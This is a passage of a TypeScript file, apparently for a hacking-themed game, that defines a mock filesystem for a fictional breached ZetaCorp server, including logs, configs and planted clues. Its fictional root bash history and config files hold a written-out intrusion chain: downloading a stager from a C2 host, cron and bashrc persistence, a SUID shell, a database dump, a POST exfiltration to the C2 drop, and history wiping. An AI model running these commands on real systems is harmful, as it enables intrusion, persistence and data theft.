import { C2_ADDRESS, EXFIL_STORY, LORE } from "./lore";

export type FsNodeType = "directory" | "file";

export interface FsNode {
  type: FsNodeType;
  mode: string;
  owner: string;
  group: string;
  mtime: string;
  size?: number;
  content?: string[];
  binary?: boolean;
}

export interface DirectoryEntry {
  name: string;
  path: string;
  node: FsNode;
}

export type FileSystem = Record<string, FsNode>;

export const HOME_PATH = "/root";

const dir = (
  mode = "drwxr-xr-x",
  owner = "root",
  group = "root",
  mtime = "Jan 15 03:47",
): FsNode => ({
  type: "directory",
  mode,
  owner,
  group,
  mtime,
});

const file = (
  content: string[],
  options: Partial<
    Pick<FsNode, "mode" | "owner" | "group" | "mtime" | "size" | "binary">
  > = {},
): FsNode => ({
  type: "file",
  mode: options.mode ?? "-rw-r--r--",
  owner: options.owner ?? "root",
  group: options.group ?? "root",
  mtime: options.mtime ?? "Jan 15 03:47",
  size: options.size ?? content.join("\n").length,
  content,
  binary: options.binary,
});

export const FILESYSTEM: FileSystem = {
  "/": dir("drwxr-xr-x", "root", "root", "Jan 12 22:11"),
  "/bin": dir("drwxr-xr-x", "root", "root", "Jan 12 17:00"),
  "/boot": dir("drwxr-xr-x", "root", "root", "Jan 12 22:11"),
  "/dev": dir("drwxr-xr-x", "root", "root", "Jan 12 22:11"),
  "/etc": dir("drwxr-xr-x", "root", "root", "Jan 15 00:02"),
  "/etc/nginx": dir("drwxr-xr-x", "root", "root", "Jan 12 21:50"),
  "/etc/sudoers.d": dir("drwxr-x---", "root", "root", "Jan 12 22:02"),
  "/etc/ssh": dir("drwxr-xr-x", "root", "root", "Jan 12 22:11"),
  "/home": dir("drwxr-xr-x", "root", "root", "Jan 10 17:00"),
  "/home/operator": dir("drwx------", "operator", "operator", "Jan 15 04:01"),
  "/home/ghost": dir("drwx------", "ghost", "ghost", "Jan 15 04:01"),
  "/home/zeta_admin": dir(
    "drwx------",
    LORE.primaryUser,
    LORE.primaryUser,
    "Jan 14 18:03",
  ),
  "/home/zeta_admin/.ssh": dir(
    "drwx------",
    LORE.primaryUser,
    LORE.primaryUser,
    "Jan 14 18:04",
  ),
  "/home/zeta_admin/documents": dir(
    "drwx------",
    LORE.primaryUser,
    LORE.primaryUser,
    "Jan 14 19:22",
  ),
  "/lib": dir("drwxr-xr-x", "root", "root", "Jan 12 22:11"),
  "/proc": dir("dr-xr-xr-x", "root", "root", "Jan 15 04:00"),
  "/proc/1": dir("dr-xr-xr-x", "root", "root", "Jan 15 04:00"),
  "/proc/312": dir("dr-xr-xr-x", "root", "root", "Jan 15 04:00"),
  "/proc/419": dir("dr-xr-xr-x", "root", "root", "Jan 15 04:00"),
  "/proc/889": dir("dr-xr-xr-x", "root", "root", "Jan 15 04:00"),
  "/proc/1024": dir("dr-xr-xr-x", "root", "root", "Jan 15 04:00"),
  "/proc/1337": dir("dr-xr-xr-x", "root", "root", "Jan 15 04:00"),
  "/proc/2048": dir("dr-xr-xr-x", "root", "root", "Jan 15 04:00"),
  "/proc/net": dir("dr-xr-xr-x", "root", "root", "Jan 15 04:00"),
  "/root": dir("drwx------", "root", "root", "Jan 15 03:47"),
  "/root/.gnupg": dir("drwx------", "root", "root", "Jan 10 18:33"),
  "/root/downloads": dir("drwxr-xr-x", "root", "root", "Jan 15 01:00"),
  "/root/exfil": dir("drwx------", "root", "root", "Jan 14 22:14"),
  "/root/tools": dir("drwxr-xr-x", "root", "root", "Jan 11 08:00"),
  "/root/tools/nmap-7.94": dir("drwxr-xr-x", "root", "root", "Jan 11 07:44"),
  "/root/tools/responder": dir("drwxr-xr-x", "root", "root", "Jan 11 07:51"),
  "/root/tools/sqlmap": dir("drwxr-xr-x", "root", "root", "Jan 11 07:58"),
  "/tmp": dir("drwxrwxrwt", "root", "root", "Jan 15 04:01"),
  "/usr": dir("drwxr-xr-x", "root", "root", "Jan 10 17:00"),
  "/usr/bin": dir("drwxr-xr-x", "root", "root", "Jan 10 17:00"),
  "/usr/local": dir("drwxr-xr-x", "root", "root", "Jan 10 17:00"),
  "/usr/local/bin": dir("drwxr-xr-x", "root", "root", "Jan 11 08:00"),
  "/var": dir("drwxr-xr-x", "root", "root", "Jan 12 10:00"),
  "/var/backups": dir("drwxr-xr-x", "root", "root", "Jan 15 03:30"),
  "/var/log": dir("drwxr-xr-x", "root", "root", "Jan 15 04:00"),
  "/var/log/apache2": dir("drwxr-x---", "root", "adm", "Jan 15 04:00"),
  "/var/log/mysql": dir("drwxr-x---", "mysql", "adm", "Jan 15 03:58"),
  "/var/log/nginx": dir("drwxr-x---", "root", "adm", "Jan 15 04:00"),
  "/var/mail": dir("drwxrwsr-x", "root", "mail", "Jan 12 10:00"),
  "/var/www": dir("drwxr-xr-x", "root", "root", "Jan 12 10:00"),
  "/var/www/html": dir(
    "drwxr-xr-x",
    LORE.webUser,
    LORE.webUser,
    "Jan 12 22:00",
  ),
  "/var/www/html/api": dir(
    "drwxr-xr-x",
    LORE.webUser,
    LORE.webUser,
    "Jan 12 22:00",
  ),

  "/bin/bash": file(
    [
      "7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00",
      "02 00 3e 00 01 00 00 00 a0 42 00 00 00 00 00 00",
      "GNU bash, version 5.2.15(1)-release (x86_64-pc-linux-gnu)",
    ],
    { mode: "-rwxr-xr-x", size: 1265648, mtime: "Jan 12 17:00", binary: true },
  ),
  "/bin/cat": file(
    [
      "7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00",
      "02 00 3e 00 01 00 00 00 30 32 00 00 00 00 00 00",
      "ELF64 GNU coreutils cat stripped",
    ],
    { mode: "-rwxr-xr-x", size: 44016, mtime: "Jan 12 17:00", binary: true },
  ),
  "/bin/ls": file(
    [
      "7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00",
      "02 00 3e 00 01 00 00 00 70 61 00 00 00 00 00 00",
      "ELF64 GNU coreutils ls stripped",
    ],
    { mode: "-rwxr-xr-x", size: 151344, mtime: "Jan 12 17:00", binary: true },
  ),
  "/bin/sh": file(
    ["7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00", "GNU dash POSIX shell"],
    { mode: "-rwxr-xr-x", size: 125688, mtime: "Jan 12 17:00", binary: true },
  ),
  "/boot/grub.cfg": file(
    [
      "set default=0",
      "set timeout=1",
      `menuentry '${LORE.hostname} hardened kernel' {`,
      "  linux /vmlinuz root=/dev/mapper/cryptroot ro quiet audit=1",
      "}",
    ],
    { mode: "-rw-------", mtime: "Jan 12 22:11" },
  ),
  "/boot/initrd.img": file(
    [
      "1f 8b 08 00 9c 41 a6 65 02 03 ec bd 7b 7c 54 d5",
      "compressed initramfs image for cryptroot-zeta-04",
    ],
    { mode: "-rw-r--r--", size: 48234496, mtime: "Jan 12 22:11", binary: true },
  ),
  "/boot/vmlinuz": file(
    [
      "7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00",
      "Linux kernel image 6.1.0-zeta-hardened",
    ],
    { mode: "-rw-r--r--", size: 11796480, mtime: "Jan 12 22:11", binary: true },
  ),
  "/dev/null": file([], { mode: "crw-rw-rw-", size: 0, mtime: "Jan 12 22:11" }),
  "/dev/random": file([], {
    mode: "crw-rw-rw-",
    size: 0,
    mtime: "Jan 12 22:11",
  }),
  "/dev/sda": file([], {
    mode: "brw-rw----",
    group: "disk",
    size: 0,
    mtime: "Jan 12 22:11",
  }),
  "/dev/sda1": file([], {
    mode: "brw-rw----",
    group: "disk",
    size: 0,
    mtime: "Jan 12 22:11",
  }),
  "/dev/tty0": file([], {
    mode: "crw--w----",
    group: "tty",
    size: 0,
    mtime: "Jan 12 22:11",
  }),
  "/dev/tty1": file([], {
    mode: "crw--w----",
    group: "tty",
    size: 0,
    mtime: "Jan 12 22:11",
  }),
  "/dev/urandom": file([], {
    mode: "crw-rw-rw-",
    size: 0,
    mtime: "Jan 12 22:11",
  }),
  "/dev/zero": file([], { mode: "crw-rw-rw-", size: 0, mtime: "Jan 12 22:11" }),
  "/etc/bash.bashrc": file(
    [
      "# system-wide .bashrc",
      '[ -z "$PS1" ] && return',
      "shopt -s checkwinsize",
    ],
    { mtime: "Jan 12 22:11" },
  ),
  "/etc/group": file(
    [
      "root:x:0:",
      "daemon:x:1:",
      "bin:x:2:",
      "adm:x:4:syslog,zeta_admin",
      "sudo:x:27:zeta_admin",
      "www-data:x:33:",
      "backup:x:34:",
      "shadow:x:42:",
      "ssh:x:101:",
      "systemd-journal:x:999:zeta_admin",
      `${LORE.primaryUser}:x:1001:`,
    ],
    { mtime: "Jan 12 22:00" },
  ),
  "/etc/crontab": file(
    [
      "SHELL=/bin/sh",
      "PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin",
      "",
      `*/5 * * * * root python3 ${LORE.beaconPath} >/dev/null 2>&1`,
      `@reboot root python3 ${LORE.beaconPath} >/dev/null 2>&1`,
      `${LORE.timerCron} root ${LORE.payloadPath} --execute --silent >/dev/null 2>&1`,
    ],
    { mtime: "Jan 15 00:02" },
  ),
  "/etc/hostname": file([LORE.hostname], { mtime: "Jan 10 17:00" }),
  "/etc/hosts": file(
    [
      "127.0.0.1 localhost",
      `${LORE.thisBoxIp} ${LORE.hostname} ${LORE.fqdn}`,
      `${LORE.dbIp} ${LORE.dbHost}`,
      `${LORE.gatewayIp} gateway.internal.zetacorp.com`,
      `${LORE.c2Host} c2-cache.internal.zetacorp.com`,
    ],
    { mtime: "Jan 15 00:01" },
  ),
  "/etc/issue": file(
    [
      "Ubuntu 22.04.5 LTS \\n \\l",
      `Asset: ${LORE.hostname}`,
      `Internal IP: ${LORE.thisBoxIp}`,
    ],
    { mtime: "Jan 10 17:00" },
  ),
  "/etc/motd": file(
    [
      `Authorized ZetaCorp personnel only. Asset ${LORE.hostname}.`,
      "All access is logged and reviewed by SOC automation.",
      `Emergency IR timer: ${LORE.timerUtc}.`,
    ],
    { mtime: "Jan 12 18:00" },
  ),
  "/etc/netplan-01-zeta.yaml": file(
    [
      "network:",
      "  version: 2",
      "  ethernets:",
      "    eth0:",
      `      addresses: [${LORE.thisBoxIp}/24]`,
      `      gateway4: ${LORE.gatewayIp}`,
      "      nameservers:",
      "        addresses: [10.0.0.2,10.0.0.3]",
      "        search: [internal.zetacorp.com]",
    ],
    { mtime: "Jan 10 17:00" },
  ),
  "/etc/nsswitch.conf": file(
    [
      "passwd: files systemd",
      "group: files systemd",
      "shadow: files",
      "hosts: files dns",
    ],
    { mtime: "Jan 10 17:00" },
  ),
  "/etc/passwd": file(
    [
      "root:x:0:0:root:/root:/bin/bash",
      "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
      "bin:x:2:2:bin:/bin:/usr/sbin/nologin",
      "sys:x:3:3:sys:/dev:/usr/sbin/nologin",
      "backup:x:34:34:backup:/var/backups:/usr/sbin/nologin",
      "systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin",
      "systemd-resolve:x:997:997:systemd Resolver:/:/usr/sbin/nologin",
      `${LORE.primaryUser}:x:1001:1001:Zeta Admin:/home/${LORE.primaryUser}:/bin/bash`,
      `${LORE.webUser}:x:33:33:www-data:/var/www:/usr/sbin/nologin`,
      `${LORE.dbUser}:x:112:119:MySQL Server:/nonexistent:/usr/sbin/nologin`,
      "redis:x:113:120::/var/lib/redis:/usr/sbin/nologin",
      "sshd:x:114:65534::/run/sshd:/usr/sbin/nologin",
      "forensics:x:1002:1002:IR Breakglass:/home/forensics:/usr/sbin/nologin",
    ],
    { mtime: "Jan 12 22:00" },
  ),
  "/etc/resolv.conf": file(
    ["nameserver 10.0.0.2", "search internal.zetacorp.com zetacorp.com"],
    { mtime: "Jan 10 17:00" },
  ),
  "/etc/shadow": file(
    [
      "root:$y$j9T$zeta$REDACTED:20468:0:99999:7:::",
      "daemon:*:19101:0:99999:7:::",
      "bin:*:19101:0:99999:7:::",
      "sys:*:19101:0:99999:7:::",
      `${LORE.primaryUser}:$y$j9T$admin$REDACTED:20466:0:99999:7:::`,
      "forensics:!:20467:0:99999:7:::",
      `${LORE.webUser}:*:19101:0:99999:7:::`,
      `${LORE.dbUser}:!:19101:0:99999:7:::`,
      "redis:!:19101:0:99999:7:::",
      "sshd:*:19101:0:99999:7:::",
    ],
    { mode: "-rw-r-----", group: "shadow", mtime: "Jan 15 01:00" },
  ),
  "/etc/sudoers": file(
    [
      "Defaults env_reset",
      "Defaults mail_badpass",
      'Defaults secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"',
      "root ALL=(ALL:ALL) ALL",
      "%sudo ALL=(ALL:ALL) ALL",
      `# temporary IR exception expires ${LORE.timerUtc}`,
      "forensics ALL=(root) NOPASSWD: /usr/bin/journalctl, /usr/bin/tail, /usr/bin/sha256sum",
    ],
    { mode: "-r--r-----", group: "root", mtime: "Jan 12 22:02" },
  ),
  "/etc/sudoers.d/zeta-admin": file(
    [
      `${LORE.primaryUser} ALL=(root) NOPASSWD: /usr/bin/systemctl status *, /usr/bin/journalctl -u *`,
      `${LORE.primaryUser} ALL=(root) !/bin/su, !/bin/bash, !/usr/bin/vim`,
    ],
    { mode: "-r--r-----", mtime: "Jan 12 22:02" },
  ),
  "/etc/nginx/nginx.conf": file(
    [
      "user www-data;",
      "worker_processes auto;",
      "pid /run/nginx.pid;",
      "events { worker_connections 1024; }",
      "http {",
      "  access_log /var/log/nginx/access.log;",
      "  error_log /var/log/nginx/error.log warn;",
      "  include /etc/nginx/sites-enabled/*;",
      "}",
    ],
    { mtime: "Jan 12 21:50" },
  ),
  "/etc/nginx/zetacorp.conf": file(
    [
      "server {",
      "  listen 80 default_server;",
      `  server_name ${LORE.hostname} ${LORE.fqdn};`,
      "  root /var/www/html;",
      "  location /api/v2/reports {",
      "    fastcgi_pass unix:/run/php/php8.1-fpm.sock;",
      "    include fastcgi_params;",
      "  }",
      "}",
    ],
    { mtime: "Jan 12 22:00" },
  ),
  "/etc/ssh/sshd_config": file(
    [
      "Port 22",
      "Protocol 2",
      "PermitRootLogin prohibit-password",
      "PasswordAuthentication no",
      "PubkeyAuthentication yes",
      "AllowUsers root zeta_admin forensics",
      "ClientAliveInterval 120",
      "MaxAuthTries 3",
      "LogLevel VERBOSE",
      `Banner /etc/issue`,
    ],
    { mtime: "Jan 12 22:11" },
  ),
  "/etc/ssh/ssh_host_ed25519_key.pub": file(
    [
      `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeHostKeyFor${LORE.hostname} root@${LORE.hostname}`,
    ],
    { mtime: "Jan 12 22:11" },
  ),
  "/etc/ssh/ssh_host_rsa_key.pub": file(
    [
      `ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDZetaHostKeyREDACTED root@${LORE.hostname}`,
    ],
    { mtime: "Jan 12 22:11" },
  ),

  "/home/zeta_admin/.bash_history": file(
    [
      "date -u",
      "hostname -f",
      `ssh root@${LORE.thisBoxIp}`,
      `mysql -h ${LORE.dbHost} -u ${LORE.primaryUser} -p`,
      `grep ${LORE.torOperatorIp} /var/log/auth.log`,
      "sudo journalctl -u apache2 --since today",
      "sudo journalctl -u nginx --since '2026-01-15 03:00'",
      "tail -f /var/log/auth.log",
      "sha256sum /root/payload.elf",
      "scp incident-notes.txt forensics@10.0.0.11:/cases/zetacorp/",
    ],
    {
      mode: "-rw-------",
      owner: LORE.primaryUser,
      group: LORE.primaryUser,
      mtime: "Jan 14 18:03",
    },
  ),
  "/home/zeta_admin/incident-notes.txt": file(
    [
      "Incident notes - draft",
      `Unexpected root login from ${LORE.torOperatorIp}.`,
      `Beacon egress observed from ${LORE.thisBoxIp} to ${C2_ADDRESS}.`,
      "Do not confront the operator on-box; preserve volatile evidence first.",
    ],
    { owner: LORE.primaryUser, group: LORE.primaryUser, mtime: "Jan 15 03:12" },
  ),
  "/home/zeta_admin/.ssh/authorized_keys": file(
    [
      `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIZetaAdminWorkstationKey ${LORE.primaryUser}@ztc-laptop-22`,
      `ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCghostLineKeyREDACTED ${LORE.operators.handle}@${LORE.operators.torRelay}`,
    ],
    {
      mode: "-rw-------",
      owner: LORE.primaryUser,
      group: LORE.primaryUser,
      mtime: "Jan 15 03:57",
    },
  ),
  "/home/zeta_admin/.ssh/known_hosts": file(
    [
      `${LORE.dbHost} ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDbHostKeyREDACTED`,
      `${LORE.thisBoxIp} ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIServer04KeyREDACTED`,
    ],
    {
      mode: "-rw-------",
      owner: LORE.primaryUser,
      group: LORE.primaryUser,
      mtime: "Jan 14 18:04",
    },
  ),
  "/home/zeta_admin/documents/ir-checklist.md": file(
    [
      "# IR checklist",
      "- Preserve /var/log/auth.log, /var/log/syslog, /var/log/nginx/access.log",
      `- Confirm ${LORE.thisBoxIp} egress to ${C2_ADDRESS}`,
      `- Search for passphrase marker ${LORE.passphrase}`,
      "- Snapshot /tmp before reboot",
    ],
    { owner: LORE.primaryUser, group: LORE.primaryUser, mtime: "Jan 14 19:22" },
  ),
  "/home/zeta_admin/documents/network-notes.txt": file(
    [
      `prod web: ${LORE.hostname} ${LORE.thisBoxIp}`,
      `prod db: ${LORE.dbHost} ${LORE.dbIp}`,
      `default gateway: ${LORE.gatewayIp}`,
      `unapproved remote: ${LORE.torOperatorIp}`,
      `unapproved C2: ${C2_ADDRESS}`,
    ],
    { owner: LORE.primaryUser, group: LORE.primaryUser, mtime: "Jan 14 19:41" },
  ),
  "/home/zeta_admin/documents/vpn-recovery.conf": file(
    [
      "[Interface]",
      "PrivateKey = REDACTED",
      "Address = 10.8.0.2/32",
      "[Peer]",
      "PublicKey = REDACTED",
      "Endpoint = vpn.internal.zetacorp.com:51820",
      "AllowedIPs = 10.0.0.0/24",
    ],
    {
      mode: "-rw-------",
      owner: LORE.primaryUser,
      group: LORE.primaryUser,
      mtime: "Jan 14 19:43",
    },
  ),

  "/lib/libc.so.6": file(
    [
      "7f 45 4c 46 02 01 01 03 00 00 00 00 00 00 00 00",
      "GNU C Library stable release version 2.35",
    ],
    { mode: "-rwxr-xr-x", size: 2216304, mtime: "Jan 10 17:00", binary: true },
  ),
  "/lib/libcrypto.so.1.1": file(
    [
      "7f 45 4c 46 02 01 01 00 03 00 3e 00 01 00 00 00",
      "OpenSSL libcrypto 1.1.1 compatibility object",
    ],
    { mode: "-rw-r--r--", size: 3076992, mtime: "Jan 10 17:00", binary: true },
  ),

  "/proc/cpuinfo": file(
    [
      "processor\t: 0",
      "vendor_id\t: GenuineIntel",
      "model name\t: Intel(R) Xeon(R) CPU E5-2690 v4 @ 2.60GHz",
      "cpu cores\t: 14",
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/meminfo": file(
    [
      "MemTotal:        8172952 kB",
      "MemFree:          422196 kB",
      "MemAvailable:    2367584 kB",
      "SwapTotal:       2097148 kB",
      "SwapFree:        1891532 kB",
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/version": file(
    [
      `${LORE.hostname} ${LORE.thisBoxIp} Linux version 6.1.0-zeta-hardened (build@zetacorp) #4 SMP PREEMPT_DYNAMIC`,
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/net/tcp": file(
    [
      "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt uid timeout inode",
      `   0: 0700000A:D3D7 2F65DCB9:2329 01 00000000:00000000 02:0000012C 00000000 0 0 31117 1`,
      `   1: 0700000A:0016 C131665E:9921 01 00000000:00000000 01:00000019 00000000 0 0 30122 1`,
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/1/cmdline": file(["/sbin/init"], {
    mode: "-r--r--r--",
    size: 0,
    mtime: "Jan 15 04:00",
  }),
  "/proc/1/status": file(
    [
      "Name:\tsystemd",
      "State:\tS (sleeping)",
      "Pid:\t1",
      "PPid:\t0",
      "Uid:\t0\t0\t0\t0",
      "Gid:\t0\t0\t0\t0",
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/312/cmdline": file(["sshd: root [priv]"], {
    mode: "-r--r--r--",
    size: 0,
    mtime: "Jan 15 04:00",
  }),
  "/proc/312/environ": file(
    [
      "USER=root",
      "HOME=/root",
      `SSH_CONNECTION=${LORE.torOperatorIp} 39201 ${LORE.thisBoxIp} 22`,
    ],
    { mode: "-r--------", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/312/status": file(
    [
      "Name:\tsshd",
      "State:\tS (sleeping)",
      "Pid:\t312",
      "PPid:\t1",
      "Uid:\t0\t0\t0\t0",
      "Gid:\t0\t0\t0\t0",
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/419/cmdline": file(["nginx: worker process"], {
    mode: "-r--r--r--",
    size: 0,
    mtime: "Jan 15 04:00",
  }),
  "/proc/419/status": file(
    [
      "Name:\tnginx",
      "State:\tS (sleeping)",
      "Pid:\t419",
      "PPid:\t1",
      "Uid:\t33\t33\t33\t33",
      "Gid:\t33\t33\t33\t33",
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/889/cmdline": file(
    ["/usr/sbin/mysqld --daemonize --pid-file=/run/mysqld/mysqld.pid"],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/889/status": file(
    [
      "Name:\tmysqld",
      "State:\tS (sleeping)",
      "Pid:\t889",
      "PPid:\t1",
      "Uid:\t112\t112\t112\t112",
      "Gid:\t119\t119\t119\t119",
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/1024/cmdline": file(
    [`python3 ${LORE.beaconPath} --daemon --interval 300`],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/1024/environ": file(
    [
      `C2_HOST=${LORE.c2Host}`,
      `C2_PORT=${LORE.c2Port}`,
      `C2_KEY=${LORE.passphrase}`,
      `EXFIL_TARGET=${LORE.dbHost}`,
    ],
    { mode: "-r--------", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/1024/status": file(
    [
      "Name:\tpython3",
      "State:\tS (sleeping)",
      "Pid:\t1024",
      "PPid:\t1",
      "Uid:\t0\t0\t0\t0",
      "Gid:\t0\t0\t0\t0",
      "VmRSS:\t28672 kB",
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/1337/cmdline": file([`tor --RunAsDaemon 1 --ORPort ${LORE.c2Port}`], {
    mode: "-r--r--r--",
    size: 0,
    mtime: "Jan 15 04:00",
  }),
  "/proc/1337/status": file(
    [
      "Name:\ttor",
      "State:\tS (sleeping)",
      "Pid:\t1337",
      "PPid:\t1",
      "Uid:\t0\t0\t0\t0",
      "Gid:\t0\t0\t0\t0",
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/2048/cmdline": file(["-bash"], {
    mode: "-r--r--r--",
    size: 0,
    mtime: "Jan 15 04:00",
  }),
  "/proc/2048/environ": file(
    [
      "USER=root",
      "HOME=/root",
      `HOSTNAME=${LORE.hostname}`,
      "TERM=xterm-256color",
    ],
    { mode: "-r--------", size: 0, mtime: "Jan 15 04:00" },
  ),
  "/proc/2048/status": file(
    [
      "Name:\tbash",
      "State:\tS (sleeping)",
      "Pid:\t2048",
      "PPid:\t312",
      "Uid:\t0\t0\t0\t0",
      "Gid:\t0\t0\t0\t0",
    ],
    { mode: "-r--r--r--", size: 0, mtime: "Jan 15 04:00" },
  ),

  "/root/.bash_history": file(
    [
      "uname -a",
      `nmap -sV -p 1-65535 ${LORE.networkCidr}`,
      "cat /etc/hosts",
      `ssh -i .gnupg/id_rsa ${LORE.primaryUser}@${LORE.dbHost}`,
      `wget http://${LORE.c2Host}/tools/linpeas.sh -O /tmp/.lp`,
      "chmod +x /tmp/.lp && /tmp/.lp 2>/dev/null | tee /tmp/.out",
      "cat /etc/shadow",
      "find / -perm -u=s -type f 2>/dev/null",
      `curl -s http://${LORE.c2Host}/stager/c2.py -o ${LORE.beaconPath} && chmod +x ${LORE.beaconPath}`,
      `python3 ${LORE.beaconPath} --daemon --interval 300 &`,
      `echo '*/5 * * * * root python3 ${LORE.beaconPath} >/dev/null 2>&1' >> /etc/crontab`,
      `cp /bin/bash ${LORE.suidShellPath} && chmod u+s ${LORE.suidShellPath}`,
      "mkdir -p /root/exfil",
      `mysqldump -u ${LORE.primaryUser} -p zetacorp_prod > /tmp/dump.sql`,
      `openssl enc -aes-256-cbc -in /tmp/dump.sql -out /root/exfil/${LORE.exfilFiles[0]} -k ${LORE.passphrase}`,
      `tar czf /tmp/zeta-www.tgz /var/www/html /etc/nginx`,
      `curl -X POST http://${C2_ADDRESS}/api/drop --data-binary @/tmp/zeta-www.tgz`,
      `grep ${LORE.torOperatorIp} /var/log/auth.log`,
      "cat /proc/1024/environ",
      "rm /tmp/dump.sql /tmp/.out /tmp/.lp",
      "history -c && history -w",
    ],
    { mode: "-rw-------", mtime: "Jan 15 03:47" },
  ),
  "/root/.bashrc": file(
    [
      "# ~/.bashrc: executed by bash(1) for non-login shells.",
      "export HISTFILE=/dev/null",
      "export HISTSIZE=0",
      "export HISTFILESIZE=0",
      "alias ls='ls --color=auto'",
      `source ${LORE.envPath} 2>/dev/null`,
      `nohup python3 ${LORE.beaconPath} >/dev/null 2>&1 &`,
    ],
    { mtime: "Jan 15 00:01" },
  ),
  "/root/.profile": file(
    [
      "# ~/.profile: executed by the command interpreter for login shells.",
      'if [ -d "$HOME/.local/bin" ]; then',
      '    PATH="$HOME/.local/bin:$PATH"',
      "fi",
    ],
    { mtime: "Oct 15  2023" },
  ),
  "/root/.secret": file(
    [
      "... do not trust the sysadmin.",
      "... they are already compromised.",
      "... you are not the only one in this system.",
      "... check /proc/net/tcp for other connections.",
      "... the beacon runs every 300 seconds.",
      `... they will notice the logs. wipe them before ${LORE.timerUtc}.`,
      `... operator path: ${EXFIL_STORY.operatorRoute}`,
      "                              - g",
    ],
    { mode: "-rw-------", mtime: "Jan 15 02:14" },
  ),
  "/root/.session_token": file(
    [
      "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoicm9vdCIsInJvbGUiOiJzdXBlcmFkbWluIiwiZXhwIjoxNzY4NTQ0MDAwLCJqdGkiOiJkYXJrLW1hdHRlci12b2lkIn0.REDACTED",
    ],
    { mode: "-rw-------", mtime: "Jan 15 03:44" },
  ),
  "/root/README-FIRST.txt": file(
    [
      "If you found this shell, you inherited a compromised host.",
      EXFIL_STORY.warning,
      `This box: ${LORE.thisBoxIp} (${LORE.hostname})`,
      `C2: ${C2_ADDRESS}`,
      `Timer: ${LORE.timerUtc}`,
      "",
      "Start with:",
      "  cat /var/log/auth.log",
      "  cat /proc/1024/environ",
      "  strings /root/payload.elf",
    ],
    { mode: "-rw-------", mtime: "Jan 15 03:50" },
  ),
  "/root/payload.elf": file(
    [
      "7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00",
      "02 00 3e 00 01 00 00 00 40 10 40 00 00 00 00 00",
      "50 48 00 00 00 00 00 00 00 00 00 00 40 00 38 00",
      `2f 61 70 69 2f 62 65 61 63 6f 6e 00 ${LORE.passphrase}`,
      `ELF64 payload marker: ${LORE.implantName}`,
    ],
    { mode: "-rwxr-xr-x", size: 31337, mtime: "Jan 14 23:58", binary: true },
  ),
  "/root/secret.txt": file(
    [
      "-----BEGIN PGP MESSAGE-----",
      "",
      `EXFIL TARGET : ${LORE.dbHost}`,
      `PAYLOAD      : ${LORE.payloadPath}`,
      `DROP ZONE    : ${C2_ADDRESS}`,
      `TIMER        : ${LORE.timerIso}`,
      `PASSPHRASE   : ${LORE.passphrase}`,
      "",
      "DO NOT EXECUTE BEFORE TIMER.",
      "DESTROY THIS FILE AFTER READING.",
      "",
      "-----END PGP MESSAGE-----",
    ],
    { mode: "-rw-------", mtime: "Jan 15 00:01" },
  ),
  "/root/.gnupg/id_rsa": file(
    [
      "-----BEGIN OPENSSH PRIVATE KEY-----",
      "b3BlbnNzaC1rZXktdjEAAAAA...REDACTED...AAAA",
      "MIIEowIBAAKCAQEA0Z3VS5JJcds3xHn/ygWep4PAtEsHGaaN/FiGAhfEEBvpHxvb",
      "BFiLUc+HcEzm8XIJQ5M+gZCTUmQilKGlXoMt4rT6rqbVKHH5Jjb2OdHxl9wUW2z",
      "VBH3nrfkL5X8pQ2mT7yR6cW4uN9sJ1kE0oA3dM...REDACTED...f8gHj==",
      "-----END OPENSSH PRIVATE KEY-----",
    ],
    { mode: "-rw-------", mtime: "Jan 10 18:12" },
  ),
  "/root/.gnupg/id_rsa.pub": file(
    [
      `ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC0Z3VS5JJcds3xHnREDACTED root@${LORE.hostname}`,
    ],
    { mtime: "Jan 10 18:12" },
  ),
  "/root/.gnupg/pubring.kbx": file(
    [
      `pub   rsa4096 2026-01-10 [SC] [expires: 2026-01-17]`,
      `uid           [ultimate] ${LORE.operators.handle} <ops@${LORE.domain}>`,
      `sub   rsa4096 2026-01-10 [E]`,
    ],
    { mode: "-rw-------", size: 1200, mtime: "Jan 10 18:33", binary: true },
  ),
  "/root/.gnupg/trustdb.gpg": file(
    [
      "99 01 0d 04 68 9a 19 a0 01 08 00 00 00 00 00 00",
      `trusted-key ${LORE.operators.handle}`,
    ],
